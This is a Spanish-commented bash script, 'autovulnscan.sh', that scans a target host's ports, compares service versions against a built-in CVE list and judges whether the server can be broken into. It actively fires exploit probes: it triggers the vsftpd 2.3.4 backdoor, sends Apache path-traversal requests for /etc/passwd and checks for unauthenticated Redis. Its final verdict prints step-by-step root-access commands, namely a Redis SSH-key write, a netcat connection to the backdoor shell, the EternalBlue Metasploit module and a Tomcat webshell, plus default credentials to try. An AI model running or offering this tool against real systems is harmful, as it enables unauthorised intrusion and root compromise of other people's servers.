#!/bin/bash
# autovulnscan.sh
# Escaneo automatico de vulnerabilidades: puertos -> versiones -> comparacion
# contra una base de CVEs locales -> veredicto de si existe una conexion
# explotable para ganar acceso al servidor.
#
# Uso:  ./autovulnscan.sh <IP_o_dominio> [puertos]
#       ./autovulnscan.sh 192.168.1.50          (top 1000 puertos)
#       ./autovulnscan.sh 192.168.1.50 -p-       (TODOS los 65535 puertos)
#       ./autovulnscan.sh 10.0.0.7 "21,22,80,445,3306,6379,8080"
#
# Requisitos (opcionales, degrada con gracia): nmap, curl, nc
# Salida: reporte en /tmp/autovulnscan_<host>_<ts>.txt
# Compatible con Linux y macOS (BSD grep/netcat, sin timeout).

set -u
TARGET="${1:?Uso: $0 <IP_o_dominio> [puertos]}"
PORTS="${2:-}"
TS=$(date +%Y%m%d_%H%M%S)
OUT="/tmp/autovulnscan_${TARGET//[.\/:]/_}_${TS}.txt"
WORK="/tmp/.avs_${TS}"
mkdir -p "$WORK"

C_G='\033[0;32m'; C_R='\033[0;31m'; C_Y='\033[0;33m'; C_B='\033[1;34m'; C_E='\033[0m'
SCORE=0
declare -a FINDINGS=()

log()  { echo -e "$1" | tee -a "$OUT"; }
ok()   { log "${C_G}[+]${C_E} $1"; }
bad()  { log "${C_R}[-]${C_E} $1"; }
warn() { log "${C_Y}[!]${C_E} $1"; }
hdr()  { log "\n${C_B}=== $1 ===${C_E}"; }
score_add() { SCORE=$((SCORE + $1)); }

# compatibilidad: 'timeout' no existe en macOS
if command -v perl >/dev/null 2>&1; then
    TMO() { perl -e 'alarm shift; exec @ARGV' "$@"; }
elif command -v timeout >/dev/null 2>&1; then
    TMO() { timeout "$@"; }
else
    TMO() { "$@"; }
fi

test_port() {
    if command -v nc >/dev/null 2>&1; then
        nc -z -G 3 -w 3 "$TARGET" "$1" >/dev/null 2>&1 && return 0
        TMO 3 bash -c "echo >/dev/tcp/$TARGET/$1" 2>/dev/null && return 0
        return 1
    fi
    TMO 3 bash -c "echo >/dev/tcp/$TARGET/$1" 2>/dev/null
}

log "=================================================="
log " autovulnscan | objetivo: $TARGET | $(date)"
log "=================================================="

# ---------------------------------------------------------------
# 1. Descubrimiento de puertos
# ---------------------------------------------------------------
hdr "1. ESCANEO DE PUERTOS"

if command -v nmap >/dev/null 2>&1; then
    case "$PORTS" in
        -p-|all|ALL) ok "Escaneo de TODOS los puertos (65535) solicitado"; nmap -Pn -n -p- -sV --version-light -T4 "$TARGET" -oN "$WORK/nmap.txt" >/dev/null 2>&1;;
        *) if [ -n "$PORTS" ]; then
               nmap -Pn -n -p "$PORTS" -sV --version-light -T4 "$TARGET" -oN "$WORK/nmap.txt" >/dev/null 2>&1
           else
               nmap -Pn -n --top-ports 1000 -sV --version-light -T4 "$TARGET" -oN "$WORK/nmap.txt" >/dev/null 2>&1
           fi;;
    esac
    OPEN_PORTS=$(grep -E '^[0-9]+/tcp[[:space:]]+open' "$WORK/nmap.txt" | awk '{print $1","$3","$4}' | sed 's|/tcp||')
    count=$(echo "$OPEN_PORTS" | grep -c .)
    [ "$count" -gt 0 ] && ok "$count puertos abiertos encontrados" || { bad "Sin puertos abiertos (o nmap fallo). Saliendo."; exit 1; }
    log "Puerto|Servicio|Version detectada:"
    echo "$OPEN_PORTS" | tee -a "$OUT"
else
    warn "nmap no disponible, usando escaneo bash con /dev/tcp (solo puertos comunes)"
    PORTS_DEFAULT="21 22 23 25 53 80 110 111 135 139 443 445 873 1433 2049 3306 3389 5432 5900 6379 8080 8443 9200 11211 27017"
    OPEN_PORTS=""
    for p in $PORTS_DEFAULT; do
        if test_port "$p"; then OPEN_PORTS="$OPEN_PORTS$p,unknown,"; ok "puerto $p abierto"; fi
    done
    [ -z "$OPEN_PORTS" ] && { bad "Sin puertos abiertos. Saliendo."; exit 1; }
fi

# ---------------------------------------------------------------
# 2. Base de datos local de CVEs (servicio, limite_version, cve, severidad, exploit)
#    Si la version del banner <= limite => vulnerable
# ---------------------------------------------------------------
hdr "2. COMPARACION CONTRA BASE DE VULNERABILIDADES"

# vcmp A B -> imprime 1 si A <= B (comparacion numerica portable de versiones)
vcmp() {
    awk -v a="$1" -v b="$2" 'BEGIN{
        split(a,pa,"."); split(b,pb,".");
        n=(length(pa)>length(pb))?length(pa):length(pb);
        for(i=1;i<=n;i++){x=(pa[i]==""?0:pa[i]+0); y=(pb[i]==""?0:pb[i]+0);
        if(x<y){print 1; exit} if(x>y){print 0; exit}}
        print 1}'
}

DB_ENTRIES=$(cat <<'DB'
tcp|21|vsftpd|2.3.4|CVE-2011-2523|CRITICAL|backdoor en codigo: connect al puerto 6200 da shell root
tcp|21|proftpd|1.3.5|CVE-2015-3306|CRITICAL|mod_copy: SITE CPFR/CPTO copia archivos a webroot -> RCE
tcp|22|openssh|4.7|CVE-2008-0166|HIGH|claves Debian OpenSSL predecibles
tcp|22|openssh|7.6|CVE-2018-15473|MEDIUM|enumeracion de usuarios valida
tcp|23|telnet|9.9|SIN-CVE|HIGH|protocolo plano: sniffing + fuerza bruta de credenciales
tcp|80|apache|2.4.49|CVE-2021-41773|CRITICAL|path traversal + RCE con mod_cgi
tcp|80|apache|2.4.50|CVE-2021-42013|CRITICAL|bypass del parche 41773, mismo traversal
tcp|80|nginx|1.6.2|CVE-2017-7529|HIGH|integer overflow en Range filtra memoria cacheada
tcp|445|samba|4.4.13|CVE-2017-7494|CRITICAL|RCE via carga de modulo compartido (SambaCry)
tcp|445|smb|4.4.13|MS17-010|CRITICAL|EternalBlue: RCE como SYSTEM sin credenciales
tcp|873|rsync|3.1.2|CVE-2017-15994|HIGH|lectura/escritura arbitraria con rsync anon
tcp|3306|mysql|5.5.51|CVE-2016-6662|CRITICAL|RCE/escalada via my.cnf y logging
tcp|5432|postgresql|9.6.0|CVE-2019-9193|HIGH|COPY FROM PROGRAM da shell si hay login valido
tcp|6379|redis|5.9.9|SIN-CVE|CRITICAL|sin auth: SAVE a crontab/authorized_keys -> shell en host
tcp|9200|elasticsearch|1.4.2|CVE-2015-1427|CRITICAL|scripting Groovy deserializado -> RCE
tcp|11211|memcached|1.5.5|CVE-2017-7171|HIGH|amplificacion + fuga de sesiones
tcp|27017|mongodb|3.6.2|SIN-CVE|HIGH|sin auth: dump completo de DB
tcp|8080|tomcat|8.0.31|CVE-2017-12617|CRITICAL|PUT arbitrario -> webshell JSP
tcp|5900|vnc|99.99|SIN-CVE|HIGH|sin password = escritorio del servidor remoto
DB
)

while IFS='|' read -r _proto _port _svc _lim _cve _sev _exploit; do
    LINE=$(echo "$OPEN_PORTS" | grep "^${_port}," | head -1)
    [ -z "$LINE" ] && continue
    BANNER=$(echo "$LINE" | cut -d',' -f3)
    BANNER_LC=$(echo "$BANNER" | tr '[:upper:]' '[:lower:]')
    SVC_LC=$(echo "$_svc" | tr '[:upper:]' '[:lower:]')
    VERSION=$(echo "$BANNER_LC" | sed -n "s/.*${SVC_LC}[^0-9]*\([0-9][0-9.]*\).*/\1/p" | head -1)
    # fallback: primer token tipo version del banner
    [ -z "$VERSION" ] && VERSION=$(echo "$BANNER_LC" | tr ' /_-' '\n' | grep -E '^[0-9]+(\.[0-9]+)+' | head -1)
    if [ -n "$VERSION" ] && [ "$(vcmp "$VERSION" "$_lim")" = "1" ]; then
        ok "MATCH: ${_svc} ${VERSION} <= ${_lim} en puerto ${_port} -> ${_cve} (${_sev})"
        log "      Exploit: ${_exploit}"
        FINDINGS+=("PORT ${_port} ${_svc} ${VERSION} ${_cve} ${_sev} ${_exploit}")
        case "$_sev" in CRITICAL) score_add 40;; HIGH) score_add 25;; MEDIUM) score_add 10;; *) score_add 3;; esac
    else
        bad "No vulnerable: ${_svc} puerto ${_port} (banner: ${BANNER:-?}) vs limite ${_lim}"
    fi
done <<< "$DB_ENTRIES"

# ---------------------------------------------------------------
# 3. Chequeos activos de conexiones explotables (prueba real)
# ---------------------------------------------------------------
hdr "3. PRUEBAS ACTIVAS DE CONEXION EXPLOTABLE"

# 3.1 vsftpd 2.3.4 backdoor: puerto 6200 tras login
if test_port 21; then
    B21=$(TMO 3 nc "$TARGET" 21 </dev/null 2>/dev/null | head -1)
    log "Banner FTP: ${B21:-sin banner}"
    if echo "$B21" | grep -q "2.3.4"; then
        printf 'USER x:PWNED\r\nPASS y\r\n' | TMO 2 nc "$TARGET" 21 >/dev/null 2>&1
        sleep 1
        if test_port 6200; then
            ok "CONFIRMADO: backdoor vsftpd activo, puerto 6200 abierto -> SHELL ROOT"
            FINDINGS+=("ACTIVE vsftpd-backdoor shell root CVE-2011-2523")
            score_add 60
        fi
    fi
fi

# 3.2 Redis sin autenticacion -> escritura de clave SSH / cron
if test_port 6379 && command -v nc >/dev/null 2>&1; then
    RESP=$(printf 'PING\r\n' | TMO 3 nc "$TARGET" 6379 2>/dev/null | head -1)
    if echo "$RESP" | grep -q PONG; then
        ok "CONFIRMADO: Redis SIN contrasena (PING->PONG) -> escritura en disco y shell"
        RESP2=$(printf 'CONFIG GET dir\r\n' | TMO 3 nc "$TARGET" 6379 2>/dev/null | head -2 | tail -1)
        log "      dir actual: ${RESP2:-?}   (guardar clave en /root/.ssh o cron -> acceso al sv)"
        FINDINGS+=("ACTIVE redis-unauth RCE posible en 6379")
        score_add 60
    fi
fi

# 3.3 Apache 2.4.49/50 traversal
if test_port 80; then
    for enc in "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" "/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd"; do
        CODE=$(curl -sk -o "$WORK/trav" -w '%{http_code}' --max-time 5 "http://$TARGET$enc" 2>/dev/null)
        if [ "$CODE" = "200" ] && grep -q "root:" "$WORK/trav" 2>/dev/null; then
            ok "CONFIRMADO: path traversal Apache activo -> lectura de archivos (+RCE con mod_cgi)"
            FINDINGS+=("ACTIVE apache-traversal CVE-2021-41773/42013 puerto 80")
            score_add 60
            break
        fi
    done
fi

# 3.4 FTP anonimo
if test_port 21 && command -v curl >/dev/null 2>&1; then
    LS=$(curl -s --max-time 5 "ftp://anonymous:anon@$TARGET/" 2>/dev/null | head -5)
    [ -n "$LS" ] && { ok "CONFIRMADO: FTP anonimo habilitado, contenido:"; log "      $LS"; FINDINGS+=("ACTIVE ftp-anon puerto 21"); score_add 15; }
fi

# 3.5 Telnet plano
if test_port 23; then
    B23=$(TMO 3 nc "$TARGET" 23 </dev/null 2>/dev/null | head -1)
    [ -n "$B23" ] && { warn "Telnet expuesto: $B23 (fuerza bruta de credenciales triviable)"; FINDINGS+=("ACTIVE telnet puerto 23"); score_add 15; }
fi

# 3.6 SMB / EternalBlue check con nmap
if test_port 445 && command -v nmap >/dev/null 2>&1; then
    nmap -Pn -n -p 445 --script smb-vuln-ms17-010 "$TARGET" -oN "$WORK/ms17.txt" >/dev/null 2>&1
    if grep -qi "VULNERABLE" "$WORK/ms17.txt" 2>/dev/null; then
        ok "CONFIRMADO: MS17-010 (EternalBlue) vulnerable -> RCE como SYSTEM"
        FINDINGS+=("ACTIVE ms17-010 puerto 445")
        score_add 70
    else
        bad "MS17-010 no vulnerable (o parcheado)"
    fi
fi

# 3.7 HTTP: detectar credenciales por defecto en paneles comunes
if test_port 80 || test_port 8080; then
    for pp in 80 8080; do
        test_port $pp || continue
        TITLE=$(curl -sk --max-time 5 "http://$TARGET:$pp/" 2>/dev/null | tr '[:upper:]' '[:lower:]' | sed -n 's/.*<title>\([^<]*\)<\/title>.*/\1/p' | head -1)
        [ -n "$TITLE" ] && log "Puerto $pp titulo: $TITLE"
        case "$TITLE" in
            *"tomcat"*) warn "Tomcat detectado en $pp: probar /manager/html con tomcat:s3cret, admin:admin"; FINDINGS+=("NOTE tomcat-panel $pp credenciales por defecto probables"); score_add 10;;
            *"phpmyadmin"*) warn "phpMyAdmin expuesto en $pp: probar root sin password"; FINDINGS+=("NOTE phpmyadmin $pp"); score_add 10;;
        esac
    done
fi

# ---------------------------------------------------------------
# 4. VEREDICTO
# ---------------------------------------------------------------
hdr "4. VEREDICTO FINAL"

if [ ${#FINDINGS[@]} -eq 0 ]; then
    log "${C_R}No se detectaron rutas de explotacion conocidas contra $TARGET.${C_E}"
    log "Sugerencias: ampliar puertos (-p-), escanear UDP, o revisar apps web manualmente."
elif [ $SCORE -ge 60 ]; then
    log "${C_G}>>> SI: existe una conexion explotable para ganar acceso al servidor.${C_E}"
    log "    Puntuacion de riesgo: $SCORE (CRITICA)"
    log "    Via recomendada (en orden de fiabilidad):"
    for f in "${FINDINGS[@]}"; do log "      - $f"; done
    log ""
    log "    Ejemplo de conexion de acceso (segun hallazgo):"
    log "      redis unauth    -> redis-cli -h $TARGET; CONFIG SET dir /root/.ssh; guardar clave pub; ssh root@$TARGET"
    log "      vsftpd backdoor -> nc $TARGET 6200  (shell directa)"
    log "      eternalblue     -> msfconsole: use exploit/windows/smb/ms17_010_eternalblue"
    log "      apache trav     -> curl 'http://$TARGET/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'id' con mod_cgi"
    log "      tomcat          -> desplegar WAR con webshell en /manager/html"
elif [ $SCORE -ge 25 ]; then
    log "${C_Y}>>> POSIBLE: hay vectores pero requieren credenciales o condiciones extra.${C_E}"
    log "    Puntuacion de riesgo: $SCORE (ALTA/MEDIA)"
    for f in "${FINDINGS[@]}"; do log "      - $f"; done
else
    log "${C_Y}>>> BAJO: solo hallazgos informativos, no hay acceso directo evidente.${C_E}"
    for f in "${FINDINGS[@]}"; do log "      - $f"; done
fi

log ""
log "Reporte guardado en: $OUT"
exit 0
